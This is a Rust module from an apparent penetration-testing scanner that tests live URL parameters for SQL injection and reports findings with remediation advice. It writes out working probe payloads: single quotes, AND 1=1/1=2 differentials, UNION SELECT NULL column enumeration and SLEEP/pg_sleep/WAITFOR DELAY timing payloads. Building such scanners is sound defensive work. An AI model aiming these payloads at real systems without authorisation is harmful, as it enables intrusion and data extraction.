//! SQL injection testing.
//!
//! Real, evidence-driven validation against live parameters:
//!
//! 1. **Baseline** — request the endpoint unmodified and record
//!    status / body length / body digest.
//! 2. **Error-based** — inject a single quote and match a catalogue of
//!    database error signatures. A DB error in the response is proof the
//!    input reached an SQL parser.
//! 3. **Boolean-based differential** — compare `AND 1=1` against
//!    `AND 1=2`. When the true branch reproduces the baseline and the false
//!    branch differs materially, the parameter is controlling a SQL
//!    predicate.
//! 4. **Union-based** — only attempted once a boolean/error signal exists;
//!    determines the column count and tests whether an injected marker is
//!    reflected back in the result set.
//! 5. **Time-based blind** — only attempted once a boolean/error signal
//!    exists and only when explicitly enabled, using a 3-second delay
//!    compared against the baseline latency.
//!
//! Safety: payloads never contain destructive statements. The only writes
//! are read-only `SELECT`/`sleep` expressions.

use super::discovery::{get_param, percent_decode, set_param, Discovered};
use super::{ParamTarget, RedTeamContext};
use crate::types::{redteam_cat, RedTeamTest, Severity};

/// DBMS error signatures (doctrine: cite the exact signature seen).
const DB_ERROR_SIGNATURES: &[(&str, &str)] = &[
    ("you have an error in your sql syntax", "MySQL/MariaDB"),
    ("warning: mysql_", "MySQL/MariaDB"),
    ("valid mysql result", "MySQL/MariaDB"),
    ("mysql_fetch_array", "MySQL/MariaDB"),
    ("pg_query()", "PostgreSQL"),
    ("pg_exec()", "PostgreSQL"),
    ("postgresql query failed", "PostgreSQL"),
    ("unterminated quoted string", "PostgreSQL"),
    ("sqlite3::query", "SQLite"),
    ("sqlite/jdbcdriver", "SQLite"),
    (
        "microsoft ole db provider for sql server",
        "Microsoft SQL Server",
    ),
    (
        "unclosed quotation mark after the character string",
        "Microsoft SQL Server",
    ),
    ("system.data.sqlclient.sqlexception", "Microsoft SQL Server"),
    ("ora-00933", "Oracle"),
    ("ora-01756", "Oracle"),
    ("quoted string not properly terminated", "Oracle"),
    ("db2 sql error", "IBM Db2"),
    ("syntax error at or near", "PostgreSQL / Db2 / Generic"),
    ("sqlstate", "Generic JDBC"),
    ("odbc sql server driver", "Microsoft SQL Server"),
];

/// Run SQL injection testing across all discovered parameters.
pub async fn run(ctx: &RedTeamContext, discovered: &Discovered) -> Vec<RedTeamTest> {
    let mut findings: Vec<RedTeamTest> = Vec::new();

    for target in &discovered.targets {
        if !ctx.budget_left() {
            break;
        }
        // The parameter value must be injectable — numeric-looking values
        // (id=1) are the classic SQLi carriers; skip obvious file/blob
        // parameters to avoid wasting probes.
        if is_unlikely_sql_param(&target.param) {
            continue;
        }

        // The original parameter value is needed to neutralise echoed
        // input during every differential comparison.
        let baseline_value = get_param(&target.url, &target.param)
            .map(|v| percent_decode(&v))
            .unwrap_or_default();
        let Some(base) = fetch_baseline(ctx, target).await else {
            continue;
        };

        let mut tests: Vec<RedTeamTest> = Vec::new();

        // ---- 1. error-based -------------------------------------------------
        let quote_probe = inject(target, "'");
        if let Some(resp) = request(ctx, &quote_probe).await {
            if let Some((sig, dbms)) = match_db_error(&resp.body) {
                tests.push(RedTeamTest {
                    category: redteam_cat::SQLI.to_string(),
                    technique: "error-based (single quote)".into(),
                    target_url: target.url.clone(),
                    parameter: Some(target.param.clone()),
                    payload: "'".into(),
                    severity: Severity::Critical,
                    confidence: "CONFIRMED".into(),
                    evidence: format!(
                        "GET {} -> HTTP {}; database error signature {:?} ({}) present in response body",
                        quote_probe, resp.status, sig, dbms
                    ),
                    description: format!(
                        "The `{}` parameter is concatenated into an SQL statement: injecting a single quote aborts the query and the database engine ({}) returns its error text directly to the client. This is unauthenticated SQL injection.",
                        target.param, dbms
                    ),
                    remediation: "Use parameterised queries / prepared statements. Never interpolate user input into SQL. Suppress engine error text in production responses.".into(),
                    mitre: Some("T1190".into()),
                    cwe: Some("CWE-89".into()),
                    cvss: Some(9.8),
                });
            }
        }

        // ---- 2. boolean-based differential ----------------------------------
        const TRUE_PAYLOAD: &str = "1 AND 1=1";
        const FALSE_PAYLOAD: &str = "1 AND 1=2";
        let true_url = inject(target, TRUE_PAYLOAD);
        let false_url = inject(target, FALSE_PAYLOAD);
        let (t_resp, f_resp) = (
            request(ctx, &true_url).await,
            request(ctx, &false_url).await,
        );
        let bool_signal = match (&t_resp, &f_resp) {
            (Some(t), Some(f)) => {
                boolean_difference(&base, t, f, &baseline_value, TRUE_PAYLOAD, FALSE_PAYLOAD)
            }
            _ => None,
        };
        if let Some(detail) = bool_signal {
            let severity = if detail.strong {
                Severity::Critical
            } else {
                Severity::High
            };
            let confidence = if detail.strong { "CONFIRMED" } else { "LIKELY" };
            tests.push(RedTeamTest {
                category: redteam_cat::SQLI.to_string(),
                technique: "boolean-based differential".into(),
                target_url: target.url.clone(),
                parameter: Some(target.param.clone()),
                payload: "1 AND 1=1  /  1 AND 1=2".into(),
                severity,
                confidence: confidence.into(),
                evidence: format!(
                    "baseline: HTTP {} len={} | `AND 1=1`: HTTP {} len={} | `AND 1=2`: HTTP {} len={} | after removing the echoed payload from both injected responses: true≈baseline: {}, true≠false: {}",
                    base.status, base.body_len,
                    t_resp.as_ref().map(|r| r.status).unwrap_or(0), t_resp.as_ref().map(|r| r.body_len).unwrap_or(0),
                    f_resp.as_ref().map(|r| r.status).unwrap_or(0), f_resp.as_ref().map(|r| r.body_len).unwrap_or(0),
                    detail.true_matches_baseline,
                    detail.false_differs
                ),
                description: format!(
                    "The `{}` parameter is evaluated inside a SQL predicate. The always-true condition reproduces the unmodified response while the always-false condition produces a materially different response, proving the value is concatenated into a SQL query.",
                    target.param
                ),
                remediation: "Use parameterised queries / prepared statements for every value reaching a SQL statement. Apply an allow-list on the parameter's expected type.".into(),
                mitre: Some("T1190".into()),
                cwe: Some("CWE-89".into()),
                cvss: Some(9.8),
            });
        }

        // ---- 3. union-based (only after a signal) ---------------------------
        if !tests.is_empty() && ctx.budget_left() {
            if let Some(u) = union_probe(ctx, target, &base, &baseline_value).await {
                tests.push(u);
            }
        }

        // ---- 4. time-based blind (only after a signal) ----------------------
        if !tests.is_empty() && ctx.opts.allow_time_based_sqli && ctx.budget_left() {
            if let Some(tb) = time_based_probe(ctx, target, &base).await {
                tests.push(tb);
            }
        }

        for t in tests {
            if !findings.iter().any(|f| {
                f.parameter == t.parameter
                    && f.technique == t.technique
                    && f.target_url == t.target_url
            }) {
                findings.push(t);
            }
        }
    }

    findings
}

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

/// A captured HTTP response with the fields the differentials need.
#[derive(Debug, Clone)]
pub struct Resp {
    pub status: u16,
    pub body_len: usize,
    pub body: String,
    pub elapsed_ms: u128,
    /// The raw `Location` header, when the response carried one.
    pub location: Option<String>,
    /// Response headers (name → value), lower-cased names.
    pub headers: Vec<(String, String)>,
    /// The response `Content-Type` (lower-cased), empty when absent.
    pub content_type: String,
}

/// Fetch the unmodified baseline for a target.
///
/// The baseline is the endpoint exactly as recon found it (original
/// parameter values, not a synthetic `1`) so that "the true branch
/// reproduces normal behaviour" is a meaningful claim.
async fn fetch_baseline(ctx: &RedTeamContext, target: &ParamTarget) -> Option<Resp> {
    request(ctx, &target.url).await
}

/// Issue a GET and capture the response.
///
/// Every probe in every suite funnels through here, so this is the single
/// place where the budget, the scope gate and the egress governor are
/// applied. A module can therefore never accidentally bypass the perimeter.
pub async fn request(ctx: &RedTeamContext, url: &str) -> Option<Resp> {
    ctx.pace().await;
    let started = std::time::Instant::now();
    let (resp, _permit) = ctx.get(url).await?;
    ctx.note_request(url);
    Some(capture(resp, started).await)
}

/// Issue a POST with an `application/x-www-form-urlencoded` body.
///
/// The enumeration module needs this because real applications expose login
/// forms over POST. Probing those with a GET query string hits a 404/405 and
/// hides the very differential we are looking for.
pub async fn post_form(
    ctx: &RedTeamContext,
    url: &str,
    fields: &[(String, String)],
) -> Option<Resp> {
    ctx.pace().await;
    let started = std::time::Instant::now();
    let (resp, _permit) = ctx.post_form(url, fields).await?;
    ctx.note_request(url);
    Some(capture(resp, started).await)
}

/// Capture a reqwest response into the differential-friendly `Resp` shape.
async fn capture(resp: reqwest::Response, started: std::time::Instant) -> Resp {
    let status = resp.status().as_u16();
    let location = resp
        .headers()
        .get("location")
        .and_then(|v| v.to_str().ok())
        .map(|s| s.to_string());
    let headers: Vec<(String, String)> = resp
        .headers()
        .iter()
        .map(|(k, v)| {
            (
                k.as_str().to_ascii_lowercase(),
                v.to_str().unwrap_or("").to_string(),
            )
        })
        .collect();
    let content_type = headers
        .iter()
        .find(|(k, _)| k == "content-type")
        .map(|(_, v)| v.to_ascii_lowercase())
        .unwrap_or_default();
    let body = resp.text().await.unwrap_or_default();
    Resp {
        status,
        body_len: body.len(),
        body,
        elapsed_ms: started.elapsed().as_millis(),
        location,
        headers,
        content_type,
    }
}

/// Token that replaces injected payload text during response comparison.
pub const ECHO_TOKEN: &str = "\u{241F}NCECHO\u{241F}";

/// Percent-encode a value the way a URL query parameter is encoded.
fn query_encoded(v: &str) -> String {
    let mut out = String::with_capacity(v.len());
    for b in v.as_bytes() {
        match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'.' | b'_' | b'~' => {
                out.push(*b as char)
            }
            _ => out.push_str(&format!("%{:02X}", b)),
        }
    }
    out
}

/// Replace every occurrence of `payload` — and the percent/form-encoded
/// forms it may have been reflected as — with a fixed token.
///
/// Without this, an endpoint that simply echoes the injected value back
/// produces a "different" response for every probe and every differential
/// test fires on clean applications.
pub fn normalise_echo(body: &str, payload: &str) -> String {
    if payload.is_empty() {
        return body.to_string();
    }
    let mut variants: Vec<String> = vec![payload.to_string()];
    let q = query_encoded(payload);
    if q != payload {
        variants.push(q);
    }
    let f = form_urlencode(payload);
    if f != payload {
        variants.push(f);
    }
    let mut out = body.to_string();
    for v in variants {
        out = out.replace(&v, ECHO_TOKEN);
    }
    out
}

/// A coarse structural fingerprint of a response body.
///
/// Byte length is useless for comparison when the endpoint echoes the
/// injected value back (the body grows by exactly the payload length).
/// Counting structural tokens instead means an echoed payload leaves the
/// fingerprint unchanged, while a genuinely different result set changes it.
pub fn structure_fingerprint(body: &str) -> Vec<u32> {
    const TOKENS: &[&str] = &[
        "<li", "<tr", "<td", "<option", "<p>", "<div", "{\"", "\":", "},{", "],", "\n", "<a ",
    ];
    TOKENS
        .iter()
        .map(|t| body.matches(t).count() as u32)
        .collect()
}

/// True when two lengths are within 5% of each other.
fn similar_len(a: &str, b: &str) -> bool {
    if a.is_empty() || b.is_empty() {
        return a.len() == b.len();
    }
    let d = (a.len() as f64 - b.len() as f64).abs();
    d / (b.len() as f64).max(1.0) <= 0.05
}

/// `application/x-www-form-urlencoded` encoder (space -> `+`, RFC 3986 set).
fn form_urlencode(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for b in s.as_bytes() {
        match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'*' | b'-' | b'.' | b'_' => {
                out.push(*b as char)
            }
            b' ' => out.push('+'),
            _ => out.push_str(&format!("%{:02X}", b)),
        }
    }
    out
}

/// Build an injected URL for a target.
pub fn inject(target: &ParamTarget, payload: &str) -> String {
    set_param(&target.url, &target.param, payload)
}

/// Match a database error signature in a response body.
pub fn match_db_error(body: &str) -> Option<(&'static str, &'static str)> {
    let lower = body.to_ascii_lowercase();
    DB_ERROR_SIGNATURES
        .iter()
        .find(|(sig, _)| lower.contains(sig))
        .map(|(sig, dbms)| (*sig, *dbms))
}

/// Differential detail produced by the boolean test.
pub struct BoolDiff {
    pub true_matches_baseline: bool,
    pub false_differs: bool,
    pub strong: bool,
}

/// Compare true/false boolean responses against the baseline.
///
/// `baseline_value` is the original value of the probed parameter,
/// `true_payload` / `false_payload` the two injected literals. All three
/// are removed from the corresponding response before comparing, so an
/// endpoint that echoes its input cannot masquerade as a differential.
pub fn boolean_difference(
    base: &Resp,
    t: &Resp,
    f: &Resp,
    baseline_value: &str,
    true_payload: &str,
    false_payload: &str,
) -> Option<BoolDiff> {
    let t_norm = normalise_echo(&t.body, true_payload);
    let f_norm = normalise_echo(&f.body, false_payload);

    let status_differs = t.status != f.status;
    let body_differs = t_norm != f_norm;
    if !status_differs && !body_differs {
        return None;
    }

    // The true branch should reproduce the unmodified response. The original
    // parameter value is only stripped when it is long enough to identify a
    // value slot — stripping a one- or two-character value would mangle
    // unrelated parts of the body and could hide a genuine differential.
    let b_norm = if baseline_value.len() >= 3 {
        normalise_echo(&base.body, baseline_value)
    } else {
        base.body.clone()
    };
    let true_matches_baseline = t.status == base.status
        && (t_norm == b_norm
            || (similar_len(&t_norm, &b_norm)
                && structure_fingerprint(&t_norm) == structure_fingerprint(&b_norm)));

    // The false branch should differ materially from the unmodified response.
    let false_differs_from_baseline = f.status != base.status
        || !similar_len(&f_norm, &b_norm)
        || structure_fingerprint(&f_norm) != structure_fingerprint(&b_norm);

    // A *strong* signal is the unambiguous one: the always-false branch
    // returns the same status code as the baseline but a materially
    // different result set, so the parameter demonstrably controls a SQL
    // predicate. A false branch that errors out (500/400) proves less — it
    // shows the query was malformed, not that it was evaluated as a
    // boolean — so that case stays LIKELY.
    let same_status = f.status == base.status && f.status == t.status;
    let strong = true_matches_baseline && same_status && false_differs_from_baseline;
    Some(BoolDiff {
        true_matches_baseline,
        false_differs: status_differs || body_differs,
        strong,
    })
}

/// Determine the column count and test whether an injected marker is
/// reflected back in the result set.
async fn union_probe(
    ctx: &RedTeamContext,
    target: &ParamTarget,
    base: &Resp,
    baseline_value: &str,
) -> Option<RedTeamTest> {
    let marker = "NCUNION7x9";
    let mut columns = 0usize;
    let mut reflected = false;
    let mut injected_status = 0u16;
    let mut injected_len = 0usize;

    for n in 1..=10usize {
        if !ctx.budget_left() {
            break;
        }
        let nulls = (0..n).map(|_| "NULL").collect::<Vec<_>>().join(",");
        let null_payload = format!("-1 UNION SELECT {nulls}");
        let url = inject(target, &null_payload);
        let Some(r) = request(ctx, &url).await else {
            continue;
        };

        // The response must have changed for a reason other than the
        // endpoint echoing the injected text back.
        let b_norm = normalise_echo(&base.body, baseline_value);
        let r_norm = normalise_echo(&r.body, &null_payload);
        if r.status != base.status || r_norm == b_norm {
            continue;
        }
        columns = n;
        injected_status = r.status;
        injected_len = r.body_len;

        // A marker in the final column proves the row is rendered.
        let cols = (0..n.saturating_sub(1)).map(|_| "NULL").collect::<Vec<_>>();
        let cols = if cols.is_empty() {
            marker.to_string()
        } else {
            format!("{},{}", cols.join(","), marker)
        };
        let marker_payload = format!("-1 UNION SELECT {cols}");
        let url = inject(target, &marker_payload);
        if let Some(r2) = request(ctx, &url).await {
            if r2.body.contains(&marker) {
                reflected = true;
            }
        }
        break;
    }

    if columns == 0 {
        return None;
    }

    Some(RedTeamTest {
        category: redteam_cat::SQLI.to_string(),
        technique: "union-based (column enumeration)".into(),
        target_url: target.url.clone(),
        parameter: Some(target.param.clone()),
        payload: format!("-1 UNION SELECT ... ({} columns)", columns),
        severity: Severity::Critical,
        confidence: if reflected { "CONFIRMED".into() } else { "LIKELY".into() },
        evidence: format!(
            "UNION SELECT with {columns} NULL columns changed the response *after* removing the echoed payload from both sides (baseline HTTP {} len={}; injected HTTP {} len={}); marker reflection: {}",
            base.status,
            base.body_len,
            injected_status,
            injected_len,
            if reflected { "yes — injected value rendered in the result set" } else { "no — inferred from a normalised response delta" }
        ),
        description: format!(
            "The `{}` parameter accepts a UNION SELECT, which lets an attacker append arbitrary rows to the application's query result set and therefore read arbitrary data from any table the application's database user can reach.",
            target.param
        ),
        remediation: "Use parameterised queries. Additionally restrict the database account's privileges (no SELECT on system tables, separate read/write roles).".into(),
        mitre: Some("T1190".into()),
        cwe: Some("CWE-89".into()),
        cvss: Some(9.8),
    })
}

/// Time-based blind probe (only after a boolean/error signal).
async fn time_based_probe(
    ctx: &RedTeamContext,
    target: &ParamTarget,
    base: &Resp,
) -> Option<RedTeamTest> {
    const DELAY: u64 = 3;
    let base_ms = base.elapsed_ms as u64;

    // Try the most common sleep dialects; the first one that produces a
    // clear delay wins.
    let dialects = [
        ("MySQL / MariaDB", format!("1 AND SLEEP({DELAY})")),
        ("PostgreSQL", format!("1 AND pg_sleep({DELAY})")),
        (
            "Microsoft SQL Server",
            format!("1; WAITFOR DELAY '00:00:0{DELAY}'"),
        ),
        (
            "Oracle",
            format!("1 AND dbms_pipe.receive_message('a', {DELAY})"),
        ),
    ];

    for (dbms, payload) in dialects {
        if !ctx.budget_left() {
            break;
        }
        let url = inject(target, &payload);
        let Some(r) = request(ctx, &url).await else {
            continue;
        };
        let delay_ms = r.elapsed_ms as u64;
        if delay_ms >= base_ms + (DELAY as u64 * 1000 - 400) {
            return Some(RedTeamTest {
                category: redteam_cat::SQLI.to_string(),
                technique: "time-based blind".into(),
                target_url: target.url.clone(),
                parameter: Some(target.param.clone()),
                payload: payload.clone(),
                severity: Severity::High,
                confidence: "CONFIRMED".into(),
                evidence: format!(
                    "baseline latency {base_ms}ms → injected payload latency {delay_ms}ms (Δ{}ms, expected ≥{}ms); DBMS dialect matched: {dbms}",
                    delay_ms.saturating_sub(base_ms),
                    DELAY * 1000 - 400
                ),
                description: format!(
                    "The `{}` parameter is evaluated inside a SQL statement: a time-delay expression held the response for {}ms, which proves blind SQL injection. Data can be extracted one bit at a time even though no output is reflected.",
                    target.param, delay_ms
                ),
                remediation: "Use parameterised queries / prepared statements. Disable database sleep functions for the application account where possible.".into(),
                mitre: Some("T1190".into()),
                cwe: Some("CWE-89".into()),
                cvss: Some(7.5),
            });
        }
    }
    None
}

/// Parameters that are unlikely to be SQL injection carriers.
fn is_unlikely_sql_param(param: &str) -> bool {
    let p = param.to_ascii_lowercase();
    matches!(
        p.as_str(),
        "email" | "password" | "pass" | "token" | "csrf" | "_csrf" | "authenticity_token"
    ) || p.ends_with(".png")
        || p.ends_with(".jpg")
        || p.ends_with(".css")
        || p.ends_with(".js")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn resp(status: u16, body: &str) -> Resp {
        Resp {
            status,
            body_len: body.len(),
            body: body.to_string(),
            elapsed_ms: 10,
            location: None,
            headers: Vec::new(),
            content_type: "text/html".into(),
        }
    }

    #[test]
    fn detects_mysql_error_signature() {
        let r = resp(500, "You have an error in your SQL syntax near 'x'");
        assert!(match_db_error(&r.body).is_some());
    }

    #[test]
    fn detects_postgres_error_signature() {
        let r = resp(500, "ERROR: unterminated quoted string at or near \"'\"");
        assert!(match_db_error(&r.body).is_some());
    }

    #[test]
    fn no_error_signature_on_clean_response() {
        let r = resp(200, "<html><body>Hello world</body></html>");
        assert!(match_db_error(&r.body).is_none());
    }

    #[test]
    fn boolean_difference_detects_strong_signal() {
        let filler = "A".repeat(1000);
        let base = resp(200, &filler);
        let t = resp(200, &filler);
        let f = resp(200, "not found");
        let d = boolean_difference(&base, &t, &f, "test", "1 AND 1=1", "1 AND 1=2").unwrap();
        assert!(d.true_matches_baseline);
        assert!(d.false_differs);
        assert!(d.strong);
    }

    #[test]
    fn boolean_difference_ignores_identical_responses() {
        let base = resp(200, "same");
        let t = resp(200, "same");
        let f = resp(200, "same");
        assert!(boolean_difference(&base, &t, &f, "test", "1 AND 1=1", "1 AND 1=2").is_none());
    }

    #[test]
    fn boolean_difference_flags_status_change() {
        let base = resp(200, "body");
        let t = resp(200, "body");
        let f = resp(500, "error");
        let d = boolean_difference(&base, &t, &f, "test", "1 AND 1=1", "1 AND 1=2").unwrap();
        assert!(d.false_differs);
        assert!(!d.strong);
    }

    /// The classic false positive: an endpoint that simply echoes the
    /// injected value back must not look like a boolean differential.
    #[test]
    fn boolean_difference_ignores_echoed_payloads() {
        let base = resp(200, r#"{"id":"42"}"#);
        let t = resp(200, r#"{"id":"1 AND 1=1"}"#);
        let f = resp(200, r#"{"id":"1 AND 1=2"}"#);
        assert!(
            boolean_difference(&base, &t, &f, "42", "1 AND 1=1", "1 AND 1=2").is_none(),
            "an endpoint that echoes its input must not be reported as injectable"
        );
    }

    /// Echo normalisation must remove the percent- and form-encoded forms too.
    #[test]
    fn normalise_echo_removes_encoded_forms() {
        let body = "raw=' OR 1=1-- query=%27+OR+1%3D1-- path=%27%20OR%201%3D1--";
        let out = normalise_echo(body, "' OR 1=1--");
        assert!(
            !out.contains("OR 1=1"),
            "every encoded form of the payload must be removed: {out}"
        );
        assert!(out.contains(ECHO_TOKEN));
    }

    /// A structural change (different number of rows) must survive
    /// normalisation even when the payload length is similar.
    #[test]
    fn structure_fingerprint_detects_row_count_change() {
        let a = "<ul><li>one</li><li>two</li></ul>";
        let b = "<ul><li>one</li></ul>";
        assert_ne!(structure_fingerprint(a), structure_fingerprint(b));
    }

    #[test]
    fn inject_builds_param_url() {
        let t = ParamTarget {
            url: "http://h/x?a=1&b=2".into(),
            param: "b".into(),
            source: "link".into(),
        };
        assert_eq!(inject(&t, "'"), "http://h/x?a=1&b='");
    }

    #[test]
    fn unlikely_params_are_skipped() {
        assert!(is_unlikely_sql_param("password"));
        assert!(is_unlikely_sql_param("email"));
        assert!(!is_unlikely_sql_param("id"));
    }
}
